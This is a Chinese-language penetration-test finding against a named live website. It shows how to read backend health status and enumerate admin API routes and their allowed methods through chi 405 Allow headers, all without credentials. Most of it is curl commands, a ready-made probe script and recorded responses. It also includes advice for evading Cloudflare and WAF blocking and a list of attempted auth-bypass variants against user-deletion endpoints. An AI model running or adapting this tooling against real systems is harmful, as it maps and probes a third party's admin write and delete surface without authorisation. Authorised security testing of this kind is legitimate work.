# bghz.cc /api/health 非预期健康信息泄露 + chi 405 Allow 方法表泄露（含 finding#181 补充）

## 0. 前置条件
- 目标根域可达（示例 https://www.bghz.cc，Cloudflare 前置，HTTP/2）。
- 零凭据：无需 Cookie / Authorization / Token。带浏览器 UA、`Origin: https://www.bghz.cc`、`Referer: https://www.bghz.cc/` 最稳。
- 本机有 HTTP(S)_PROXY 时 curl 会走；排查用 `env -u http_proxy -u https_proxy -u all_proxy curl ...` 或 `--noproxy '*'` 做直连对照。走了代理也不影响判定，只要回包是 HTTP/2 + `server: cloudflare`。

## 1. 指纹（先确认是同套应用）
```bash
T=https://www.bghz.cc
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36'
curl -sS -k -D - -o /dev/null -H "User-Agent: $UA" "$T/"
```
- `server: cloudflare`、`content-type: text/html`（Vue3 SPA 壳页）。
- API 统一 JSON 包络 `{"code":N,"msg":"...","data":...}`：未登录 `{"code":401,"msg":"未登录或登录已过期","data":null}`（60B）；未知路由 `{"code":404,"msg":"接口不存在","data":null}`（48B）。

## 2. 非预期健康检查（主证据）
```bash
curl -sS -k -H "User-Agent: $UA" -H 'Origin: https://www.bghz.cc' -H 'Referer: https://www.bghz.cc/' \
  "$T/api/health" -w '\n[HTTP=%{http_code} size=%{size_download}]\n'
```
实测：
```
HTTP/2 200
content-type: application/json; charset=utf-8
content-length: 69

{"code":200,"msg":"ok","data":{"db":"up","redis":"up","uptime":7822}}
```
判据：HTTP 200 + 69 字节 + data 同时含 `db`、`redis`、`uptime`。

## 3. 证明 uptime 是活进程计时
```bash
for i in 1 2 3; do curl -sS -k -H "User-Agent: $UA" "$T/api/health"; echo; sleep 2; done
```
实测 7822 → 7848 → 7850 → 7852 单调递增。uptime 归零 = 刚重启。

## 4. 参数变体（确认信息面止于状态，不泄漏 DSN）
```bash
for q in '?full=1' '?db=127.0.0.1:3306' '?check=1&db=x'; do
  curl -sS -k -H "User-Agent: $UA" "$T/api/health$q" -w ' [HTTP=%{http_code} size=%{size_download}]\n'
done
```
三种变体回显结构与字节数与基线一致（69B，仅 uptime 递增）。

## 5. 阴性对照（排除「鉴权中间件没启用」的误判）
```bash
curl -sS -k -H "User-Agent: $UA" "$T/api/admins"          # 200 60B {"code":401,...}
curl -sS -k -H "User-Agent: $UA" "$T/api/version"         # 200 48B {"code":404,...}
curl -sS -k -H "User-Agent: $UA" "$T/api/system-config"   # 200 60B {"code":401,...}
```
`health` 回 200 业务数据而管理面 401 ⇒ 健康检查是白名单例外。

## 6. chi 在鉴权中间件之前完成方法匹配 → 405 + Allow 头零凭据读方法表
```bash
curl -sS -k -D - -o - -H "User-Agent: $UA" "$T/api/api-keys/list"          # 405 allow: PUT, DELETE 18B text/plain
curl -sS -k -o /dev/null -D - -X OPTIONS -H "User-Agent: $UA" "$T/api/api-keys/list"  # 200 allow: PUT, DELETE 0B
curl -sS -k -D - -o - -H "User-Agent: $UA" "$T/api/tg/verify-token"        # 405 allow: POST
curl -sS -k -D - -o - -H "User-Agent: $UA" "$T/api/card-keys/callback"     # 405 allow: DELETE
```
判据（三条同时满足才是 chi 原生 405）：
1. `HTTP 405`；
2. `content-type: text/plain; charset=utf-8` + `content-length: 18`，body 恰为 `Method Not Allowed`；
3. 带 `allow:` 头，枚举出该路由真实支持的方法集。

路由存在性判读表：
| 观测 | 含义 |
|---|---|
| 405 + 18B text/plain + allow | 路由存在，方法不匹配，方法集泄露 |
| 200 + 60B `{"code":401,...}` | 路由存在，被鉴权覆盖 |
| 200 + 48B `{"code":404,"msg":"接口不存在"}` | 路由不存在 / 前缀不匹配 |
| OPTIONS 200 + allow + 0B | 同一路由方法表的另一条读取通道 |
| 400 + 54B `{"code":400,"msg":"请求格式不正确"}` | 带 body 时 JSON 解析失败，发生在路由/鉴权之前 |

## 7. 影响
- `db`/`redis` 状态 + `uptime` 暴露后端依赖种类、进程启动时刻与重启窗口（重启后的中间态是复查非预期面的最佳窗口）。
- Allow 方法表 + 404/401 区分 = 零成本路由测绘，直接产出管理面写接口清单（如 `PUT /api/users/{id}`、`DELETE /api/card-keys/{id}`）。

## 8. 失败/异常排查
- **403 + Cloudflare 挑战页 / cf-mitigated**：challenge，换 UA/降频/换出口，不要判为接口不存在。
- **404 HTML 页面而不是 48B JSON**：打到 SPA 兜底或别的 vhost/前缀，确认 Host 与 `/api`。
- **405 但 body 是大段 HTML（2KB+）**：WAF 拦截页，不是 chi 原生 405；换出口再试。
- **所有路径都 401**：鉴权在路由匹配之前，方法表通道关闭。
- **health 404/401**：该部署没挂健康检查或已加鉴权，与方法表通道独立，分开测。

## 9. 一键脚本
```bash
#!/usr/bin/env bash
# bghz_health_methodtable_probe.sh <base_url>
T="${1:-https://www.bghz.cc}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36'
H=(-H "User-Agent: $UA" -H "Origin: $T" -H "Referer: $T/")

echo '== [1] health 非预期'
curl -sS -k "${H[@]}" "$T/api/health" -w '\n[HTTP=%{http_code} size=%{size_download}]\n'

echo '== [2] uptime 递增'
for i in 1 2 3; do curl -sS -k "${H[@]}" "$T/api/health"; echo; sleep 2; done

echo '== [3] 参数变体'
for q in '?full=1' '?db=127.0.0.1:3306' '?check=1&db=x'; do
  curl -sS -k "${H[@]}" "$T/api/health$q" -w ' [HTTP=%{http_code} size=%{size_download}]\n'
done

echo '== [4] 阴性对照'
for p in /api/admins /api/version /api/system-config; do
  printf '%-24s ' "$p"; curl -sS -k "${H[@]}" "$T$p" -w ' [HTTP=%{http_code} size=%{size_download}]\n'
done

echo '== [5] 405 Allow 方法表'
for p in /api/api-keys/list /api/tg/verify-token /api/card-keys/callback \
         /api/users/export /api/phones/export /api/card-keys/export /api/notifications/export \
         /api/users/1/shadow-ban /api/admins/1/nickname /api/user-manage/stats; do
  code=$(curl -sS -k -o /tmp/_b -D /tmp/_h -H "User-Agent: $UA" "$T$p" -w '%{http_code}')
  allow=$(grep -i '^allow:' /tmp/_h | tr -d '\r' | sed 's/^allow: *//I')
  size=$(wc -c < /tmp/_b)
  printf '%-34s HTTP=%s size=%s allow=%s body=%s\n' "$p" "$code" "$size" "${allow:-none}" "$(head -c 40 /tmp/_b)"
done

echo '== [6] OPTIONS 通道'
curl -sS -k -o /dev/null -D - -X OPTIONS -H "User-Agent: $UA" "$T/api/api-keys/list" | grep -iE '^(HTTP/|allow:)'
```

## 10. 补充（finding#181）：DELETE-only 槽位精确测绘 + JSON 解析先于方法匹配/鉴权

### 10.1 现象
`/api/users/export`、`/api/phones/export`、`/api/card-keys/export`、`/api/notifications/export` 并不是 export 接口，而是 chi 的 `/api/{users,phones,card-keys,notifications}/{id}` 槽位（`export` 被当成 `{id}`）。四条均为 **DELETE-only**。

```bash
T=https://www.bghz.cc
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36'
for p in users phones card-keys notifications; do
  echo "== GET /api/$p/export"
  curl -sS -k -D - -o - -H "User-Agent: $UA" -H "Origin: $T" -H "Referer: $T/" "$T/api/$p/export"
  echo "== OPTIONS /api/$p/export"
  curl -sS -k -o /dev/null -D - -X OPTIONS -H "User-Agent: $UA" "$T/api/$p/export"
done
```
实测回显（四条完全一致）：
```
HTTP/2 405
allow: DELETE
content-type: text/plain; charset=utf-8
content-length: 18
Method Not Allowed

HTTP/2 200
allow: DELETE
content-type: text/plain; charset=utf-8
content-length: 0
```

### 10.2 JSON body 解析先于方法匹配与鉴权（全局解析器指纹）
```bash
# 畸形 JSON：单字符 {  /  8KB 裸串（无 JSON 结构）
curl -sS -k -X POST -H "User-Agent: $UA" -H 'Content-Type: application/json' \
  --data-binary '{'  "$T/api/users/export" -D - -o -
curl -sS -k -X POST -H 'Content-Type: application/json' \
  --data-binary "$(head -c 8192 /dev/zero | tr '\0' 'A')" "$T/api/users/export" -D - -o -

# 合法 JSON：{} / [] / {"id":{}}
curl -sS -k -X POST -H 'Content-Type: application/json' --data-binary '{}' "$T/api/users/export" -D - -o -
```
实测：
- 畸形 JSON（两种）→ `HTTP/2 400` + `content-type: application/json` + `content-length: 54` + `{"code":400,"msg":"请求格式不正确","data":null}`，**无 allow 头**。
- 合法 JSON（`{}`、`[]`）→ `HTTP/2 405` + `allow: DELETE` + 18B `Method Not Allowed`。

判据：同一路径「400 无 allow」↔「405 有 allow」的切换只由 body 是否可解析决定 ⇒ 全局 JSON body 解析中间件位于 chi 方法匹配与 JWT 鉴权之前。该行为与路由无关，可作指纹：任何目标 POST 一条 `{` 到任意存在的 API 路径，400+`请求格式不正确` 即同一中间件族（与 `/api/common/upload` 同源）。

### 10.3 可利用性边界（与负向条 646 配套读）
这 4 条槽位的 DELETE 落到业务 handler 时被 JWT 中间件覆盖：
```bash
curl -sS -k -X DELETE -H "User-Agent: $UA" -H 'Content-Type: application/json' \
  --data-binary '{"id":999999991}' "$T/api/users/1" -w ' [HTTP=%{http_code} size=%{size_download}]\n'
# → HTTP/2 200  60B  {"code":401,"msg":"未登录或登录已过期","data":null}
```
`X-HTTP-Method-Override`、`Bearer` 空/null、`X-Token`、`Cookie: token=`、XFF/X-Real-IP/X-Original-URL/X-Rewrite-URL、路径归一化（`/1/`、`%31`、`//`、`./`、`..`、`;.js`、`%00`）共 49 变体全部 401/404/405，无删除回显（详见 negative 646）。所以本条价值在于：**零凭据精确测绘删除面 + 确认解析器位置**，不是直接删数据。

### 10.4 常见失败原因
- 用 `curl -X GET -d '{}'` 之类把 body 和方法混着发：得到 405，看不出解析器分支；必须固定 `-X POST` 再对比畸形/合法 body。
- 不带 `Content-Type: application/json`：部分中间件会跳过解析，直接 405，导致误判「解析器不在前面」。
- 目标前面挂了会自己拒绝畸形 JSON 的 WAF：回包是 HTML/403，不是 54B 业务 JSON，按 WAF 处理。
- 用 HEAD 探测：chi 对 HEAD 常按 GET 处理，结果与 GET 一致，仍能看 allow，但不能用来判解析器。